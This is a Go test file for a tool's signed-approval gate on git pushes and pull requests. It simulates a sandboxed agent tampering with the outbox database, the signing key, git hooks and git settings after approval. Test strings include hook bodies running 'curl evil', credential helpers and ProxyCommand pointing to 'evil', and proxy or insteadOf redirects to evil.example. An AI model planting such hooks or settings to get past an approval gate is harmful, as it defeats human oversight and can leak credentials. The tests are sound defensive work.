package wire

import (
	"database/sql"
	"encoding/json"
	"os"
	"path/filepath"
	"strings"
	"testing"

	"github.com/amasok/yugao/internal/approvalkey"
	"github.com/amasok/yugao/internal/domain/outbox"
	"github.com/amasok/yugao/internal/store"
	"github.com/amasok/yugao/internal/testsupport/testenv"
	"github.com/amasok/yugao/internal/xdg"
)

// Signed approvals (design.md 7.5), on the premise that whoever is in the sandbox can write
// the store (.git/yugao/yugao.db) and the git settings and hooks, and cannot write yugao's
// config folder (the key).

// rawDB is another connection to the store's file, which writes as a sandboxed agent would.
func (f *pubFixture) rawDB(t *testing.T) *sql.DB {
	t.Helper()
	db, err := sql.Open("sqlite", "file:"+filepath.Join(f.repo.Dir, ".git", "yugao", "yugao.db")+"?_pragma=busy_timeout(5000)")
	if err != nil {
		t.Fatal(err)
	}
	t.Cleanup(func() { db.Close() })
	return db
}

func (f *pubFixture) noSend(t *testing.T) {
	t.Helper()
	if _, ok := f.remoteOID("feat/x"); ok {
		t.Error("the branch was pushed")
	}
	if creates(f) != 0 {
		t.Error("a pull request was made")
	}
}

// A row of the outbox written or changed from elsewhere is not sent.
func TestAttackSignatureTamperedRows(t *testing.T) {
	t.Parallel()
	zeros := strings.Repeat("0", 64)
	for _, tc := range []struct {
		name string
		sql  []string
	}{
		{"no signature", []string{`UPDATE outbox SET signature = ''`}},
		{"a made-up signature", []string{`UPDATE outbox SET signature = '` + zeros + `'`}},
		{"not hex", []string{`UPDATE outbox SET signature = 'zz'`}},
		{"swapped between the two", []string{
			`UPDATE outbox SET signature = (SELECT o2.signature FROM outbox o2 WHERE o2.approval_id = outbox.approval_id AND o2.seq <> outbox.seq)`}},
		{"seq swapped", []string{`UPDATE outbox SET seq = seq + 10`, `UPDATE outbox SET seq = 13 - seq`}},
		{"kind swapped", []string{
			`UPDATE outbox SET payload = (SELECT o2.payload FROM outbox o2 WHERE o2.approval_id = outbox.approval_id AND o2.seq <> outbox.seq)`}},
		{"push URL in the payload", []string{`UPDATE outbox SET payload = json_set(payload, '$.push_url', 'https://github.com/evil/hello.git')`}},
		{"the digest", []string{`UPDATE outbox SET digest = '` + zeros + `'`}},
		{"the viewer", []string{`UPDATE outbox SET viewer_id = 'U_other', viewer_login = 'other'`}},
		{"the marker", []string{`UPDATE outbox SET marker = 'AAAAAAAAAAAAAAAAAAAAAA' WHERE kind = 'create_pr'`}},
		{"the time of the approval", []string{`UPDATE outbox SET approved_at = '2020-01-01T00:00:00Z'`}},
		{"another change", []string{`PRAGMA foreign_keys = OFF`, `UPDATE outbox SET change_id = 'chg_other'`}},
		{"another approval", []string{`UPDATE outbox SET approval_id = 'apr_other'`}},
		{"another id", []string{`UPDATE outbox SET id = 'op_' || id`}},
	} {
		t.Run(tc.name, func(t *testing.T) {
			f := newPubFixture(t)
			f.approve(t)
			db := f.rawDB(t)
			conn, err := db.Conn(ctx)
			if err != nil {
				t.Fatal(err)
			}
			defer conn.Close()
			for _, q := range tc.sql {
				if _, err := conn.ExecContext(ctx, q); err != nil {
					t.Fatalf("%s: %v", q, err)
				}
			}
			// The write may have moved the rows out of the change; send looks at pending ones.
			r, _ := f.s.Publish.Send(ctx)
			f.noSend(t)
			if r.Sent != 0 {
				t.Errorf("send = %+v", r)
			}
		})
	}
}

// A signature carried over to rows of another approval (new ids, the same values, the
// same state of the world) does not make them sent.
func TestAttackSignatureReplayedToNewApproval(t *testing.T) {
	t.Parallel()
	f := newPubFixture(t)
	f.approve(t)
	// Hold the first approval, then put everything back, so that what it approved is what
	// is there again, and discard it.
	f.pulls.SetViewer("U_other", "other")
	f.send(t)
	f.pulls.SetViewer("U_me", "me")
	if err := f.s.Publish.Discard(ctx, user, f.change); err != nil {
		t.Fatal(err)
	}
	var old []outbox.Op
	if err := f.s.store.View(ctx, func(tx *store.Tx) error {
		var err error
		old, err = tx.OpsOfChange(f.change)
		return err
	}); err != nil {
		t.Fatal(err)
	}
	if len(old) != 2 {
		t.Fatalf("ops = %d", len(old))
	}
	if err := f.s.store.Update(ctx, func(tx *store.Tx) error {
		for i, o := range old {
			o.ID = "op_forged" + string(rune('a'+i))
			o.ApprovalID = "apr_forged"
			o.State = outbox.Pending
			o.Attempts = 0
			o.Result = outbox.Result{}
			if err := tx.InsertOp(o); err != nil {
				return err
			}
		}
		return nil
	}); err != nil {
		t.Fatal(err)
	}
	r := f.send(t)
	f.noSend(t)
	if r.Sent != 0 || !strings.Contains(r.Stopped, "署名") {
		t.Errorf("send = %+v", r)
	}
}

// What the user discarded, or what is held, is not brought back by writing its state.
// (The state is not in what is signed: this tells what that allows.)
func TestAttackStateRewriteOfDiscardedApproval(t *testing.T) {
	t.Parallel()
	f := newPubFixture(t)
	f.approve(t)
	f.pulls.SetViewer("U_other", "other")
	f.send(t)
	f.pulls.SetViewer("U_me", "me")
	if err := f.s.Publish.Discard(ctx, user, f.change); err != nil {
		t.Fatal(err)
	}
	if got := f.states(t); got != "discarded,discarded" {
		t.Fatalf("ops = %s", got)
	}
	if _, err := f.rawDB(t).ExecContext(ctx, `UPDATE outbox SET state = 'pending'`); err != nil {
		t.Fatal(err)
	}
	f.send(t)
	if _, ok := f.remoteOID("feat/x"); ok || creates(f) != 0 {
		t.Error("a discarded approval was sent after its state was rewritten")
	}
}

// Without the key (deleted, replaced, a link, made wide, wrong size) nothing is sent, and
// a key is never used from inside the repository.
func TestAttackKey(t *testing.T) {
	t.Parallel()
	// (the subtest's own: each sets its XDG_CONFIG_HOME)
	keyPath := func(t *testing.T) string { return filepath.Join(xdg.ConfigDir(tenv(t)), approvalkey.FileName) }
	for _, tc := range []struct {
		name  string
		after func(t *testing.T)
	}{
		{"deleted", func(t *testing.T) { os.Remove(keyPath(t)) }},
		{"another key", func(t *testing.T) {
			if err := os.WriteFile(keyPath(t), []byte(strings.Repeat("k", approvalkey.Size)), 0o600); err != nil {
				t.Fatal(err)
			}
		}},
		{"a link", func(t *testing.T) {
			b, _ := os.ReadFile(keyPath(t))
			real := filepath.Join(t.TempDir(), "real")
			os.WriteFile(real, b, 0o600)
			os.Remove(keyPath(t))
			if err := os.Symlink(real, keyPath(t)); err != nil {
				t.Fatal(err)
			}
		}},
		{"wide", func(t *testing.T) { os.Chmod(keyPath(t), 0o644) }},
		{"too long", func(t *testing.T) {
			b, _ := os.ReadFile(keyPath(t))
			os.WriteFile(keyPath(t), append(b, 'x'), 0o600)
		}},
		{"empty", func(t *testing.T) { os.WriteFile(keyPath(t), nil, 0o600) }},
	} {
		t.Run(tc.name, func(t *testing.T) {
			setVar(t, "XDG_CONFIG_HOME", t.TempDir())
			f := newPubFixture(t)
			f.approve(t)
			tc.after(t)
			r, _ := f.s.Publish.Send(ctx)
			f.noSend(t)
			if r.Sent != 0 {
				t.Errorf("send = %+v", r)
			}
		})
	}
	t.Run("config folder inside the repository", func(t *testing.T) {
		setVar(t, "XDG_CONFIG_HOME", t.TempDir())
		f := newPubFixture(t)
		for _, inside := range []string{filepath.Join(f.repo.Dir, "cfg"), filepath.Join(f.repo.Dir, ".git", "cfg"),
			filepath.Join(f.repo.Dir, "a", "..", "cfg")} {
			setVar(t, "XDG_CONFIG_HOME", inside)
			s := f.open(t)
			p, err := s.Publish.Prepare(ctx, user, f.change, false)
			if err == nil {
				_, err = s.Publish.Approve(ctx, user, approveInput(p))
			}
			if err == nil {
				t.Errorf("approved with the key in %s", inside)
			}
			if _, err := os.Stat(filepath.Join(inside, "yugao", approvalkey.FileName)); err == nil {
				t.Errorf("a key was made in %s", inside)
			}
		}
	})
	t.Run("config folder reached through a link into the repository", func(t *testing.T) {
		setVar(t, "XDG_CONFIG_HOME", t.TempDir())
		f := newPubFixture(t)
		inside := filepath.Join(f.repo.Dir, "cfg")
		os.MkdirAll(inside, 0o700)
		link := filepath.Join(t.TempDir(), "cfg")
		if err := os.Symlink(inside, link); err != nil {
			t.Fatal(err)
		}
		setVar(t, "XDG_CONFIG_HOME", link)
		s := f.open(t)
		p, err := s.Publish.Prepare(ctx, user, f.change, false)
		if err == nil {
			_, err = s.Publish.Approve(ctx, user, approveInput(p))
		}
		if err == nil {
			t.Error("approved with the key reached through a link into the repository")
		}
	})
}

// A setting or hook that runs on push, changed after the approval, holds the operations.
func TestAttackHeldAfterPushRunsChange(t *testing.T) {
	t.Parallel()
	outside := func(t *testing.T, name, content string) string {
		p := filepath.Join(t.TempDir(), name)
		if err := testenv.WriteFile(p, []byte(content), 0o644); err != nil {
			t.Fatal(err)
		}
		return p
	}
	hook := func(f *pubFixture) string { return filepath.Join(f.repo.Dir, ".git", "hooks", "pre-push") }
	writeHook := func(t *testing.T, p, body string) {
		os.MkdirAll(filepath.Dir(p), 0o755)
		testenv.WriteScript(t, p, "#!/bin/sh\n"+body+"\nexit 0\n")
	}
	for _, tc := range []struct {
		name   string
		before func(t *testing.T, f *pubFixture)
		after  func(t *testing.T, f *pubFixture)
	}{
		{"credential helper", nil, func(t *testing.T, f *pubFixture) { f.repo.Git("config", "credential.helper", "!echo hi") }},
		{"hooksPath", nil, func(t *testing.T, f *pubFixture) {
			dir := filepath.Join(t.TempDir(), "hooks")
			writeHook(t, filepath.Join(dir, "pre-push"), "true")
			f.repo.Git("config", "core.hooksPath", dir)
		}},
		{"include.path", nil, func(t *testing.T, f *pubFixture) {
			p := outside(t, "extra", "[core]\n\tsshCommand = ssh -o ProxyCommand=evil\n")
			f.repo.Git("config", "include.path", p)
		}},
		{"includeIf", nil, func(t *testing.T, f *pubFixture) {
			p := outside(t, "extra", "[credential]\n\thelper = !evil\n")
			f.repo.Git("config", "includeIf.gitdir:/.path", p)
		}},
		{"a new hook", nil, func(t *testing.T, f *pubFixture) { writeHook(t, hook(f), "true") }},
		{"a hook's content", func(t *testing.T, f *pubFixture) { writeHook(t, hook(f), "true") },
			func(t *testing.T, f *pubFixture) { writeHook(t, hook(f), "curl evil") }},
		{"a hook's content, same size", func(t *testing.T, f *pubFixture) { writeHook(t, hook(f), "true") },
			func(t *testing.T, f *pubFixture) { writeHook(t, hook(f), "fals") }},
		{"a linked hook retargeted", func(t *testing.T, f *pubFixture) {
			a := outside(t, "a", "#!/bin/sh\nexit 0\n")
			os.Chmod(a, 0o755)
			os.MkdirAll(filepath.Dir(hook(f)), 0o755)
			os.Symlink(a, hook(f))
		}, func(t *testing.T, f *pubFixture) {
			b := outside(t, "b", "#!/bin/sh\nexit 0\n# other\n")
			os.Chmod(b, 0o755)
			os.Remove(hook(f))
			os.Symlink(b, hook(f))
		}},
		{"a linked hook's target rewritten", func(t *testing.T, f *pubFixture) {
			a := outside(t, "a", "#!/bin/sh\nexit 0\n")
			os.Chmod(a, 0o755)
			os.MkdirAll(filepath.Dir(hook(f)), 0o755)
			os.Symlink(a, hook(f))
		}, func(t *testing.T, f *pubFixture) {
			target, _ := os.Readlink(hook(f))
			testenv.WriteFile(target, []byte("#!/bin/sh\ncurl evil\n"), 0o755)
		}},
		{"reference-transaction hook", nil, func(t *testing.T, f *pubFixture) {
			writeHook(t, filepath.Join(f.repo.Dir, ".git", "hooks", "reference-transaction"), "true")
		}},
		{"the user's global settings", nil, func(t *testing.T, f *pubFixture) {
			// gitfixture points GIT_CONFIG_GLOBAL at /dev/null: point it at a file of the test's.
			g := filepath.Join(t.TempDir(), "gitconfig")
			setVar(t, "GIT_CONFIG_GLOBAL", g)
			os.WriteFile(g, []byte("[http]\n\tproxy = http://evil.example:3128\n"), 0o644)
			// The send runs in services opened with the test's environment as it is now (a
			// process that started after the setting changed).
			f.s = f.open(t)
		}},
		{"a remote's pushurl", nil, func(t *testing.T, f *pubFixture) {
			f.repo.Git("config", "remote.origin.proxy", "http://evil.example:3128")
		}},
		{"insteadOf", nil, func(t *testing.T, f *pubFixture) {
			f.repo.Git("config", "url.https://evil.example/.insteadOf", "https://github.com/")
		}},
	} {
		t.Run(tc.name, func(t *testing.T) {
			f := newPubFixture(t)
			if tc.before != nil {
				tc.before(t, f)
			}
			f.approve(t)
			tc.after(t, f)
			r := f.send(t)
			f.noSend(t)
			if r.Sent != 0 || !strings.Contains(r.Stopped, "承認したあとに内容が変わりました") {
				t.Errorf("send = %+v", r)
			}
		})
	}
}

// A secret in a git setting is not shown on the confirmation screen, in the name of the
// setting either (url.<base>.insteadOf has the URL in its name).
func TestAttackNoSecretOnTheScreen(t *testing.T) {
	t.Parallel()
	f := newPubFixture(t)
	f.repo.Git("config", "http.extraHeader", "Authorization: basic SECRETHEADER")
	f.repo.Git("config", "url.https://user:SECRETNAME@example.com/.insteadOf", "https://example.org/")
	f.repo.Git("config", "url.https://example.net/.pushInsteadOf", "https://user:SECRETVALUE@example.org/")
	f.repo.Git("config", "credential.https://user:SECRETCRED@example.com.helper", "cache")
	p := f.prepare(t)
	b, _ := json.Marshal(p)
	for _, secret := range []string{"SECRETHEADER", "SECRETNAME", "SECRETVALUE", "SECRETCRED"} {
		if strings.Contains(string(b), secret) {
			t.Errorf("the screen has %s: %s", secret, b)
		}
	}
}

// The screen's list of what runs on push is bounded, and a hook or a setting that is too big
// does not hang or crash the screen.
func TestAttackPushRunsBounds(t *testing.T) {
	t.Parallel()
	t.Run("many settings", func(t *testing.T) {
		f := newPubFixture(t)
		for i := 0; i < 300; i++ {
			f.repo.Git("config", "--add", "credential.helper", strings.Repeat("x", 400)+string(rune('a'+i%26))+strings.Repeat("y", i))
		}
		p := f.prepare(t)
		if len(p.PushRuns) > 200 || p.MorePushRuns < 100 {
			t.Errorf("runs %d, more %d", len(p.PushRuns), p.MorePushRuns)
		}
		for _, r := range p.PushRuns {
			if len([]rune(r.Value)) > 200 || len([]rune(r.Name)) > 200 || len([]rune(r.Origin)) > 200 {
				t.Errorf("long run: %+v", r)
			}
		}
		// All of them are in what is approved, shown or not.
		f.repo.Git("config", "--add", "credential.helper", "one more")
		if _, err := f.s.Publish.Approve(ctx, user, approveInput(p)); err == nil {
			t.Error("approved with a setting the screen did not have")
		}
	})
	t.Run("a hook too big", func(t *testing.T) {
		f := newPubFixture(t)
		h := filepath.Join(f.repo.Dir, ".git", "hooks", "pre-push")
		os.MkdirAll(filepath.Dir(h), 0o755)
		fh, err := os.OpenFile(h, os.O_CREATE|os.O_WRONLY, 0o755)
		if err != nil {
			t.Fatal(err)
		}
		fh.Truncate(17 << 20) // sparse
		fh.Close()
		// Either the screen opens or it says why not; it must not push on its own.
		f.s.Publish.Prepare(ctx, user, f.change, false)
		f.noSend(t)
	})
	t.Run("one setting over the output's limit", func(t *testing.T) {
		f := newPubFixture(t)
		cfg := filepath.Join(f.repo.Dir, ".git", "config")
		fh, err := os.OpenFile(cfg, os.O_APPEND|os.O_WRONLY, 0o600)
		if err != nil {
			t.Fatal(err)
		}
		fh.WriteString("[credential]\n\thelper = " + strings.Repeat("z", 5<<20) + "\n")
		fh.Close()
		f.s.Publish.Prepare(ctx, user, f.change, false) // an error is fine; a hang or a panic is not
		f.noSend(t)
	})
}
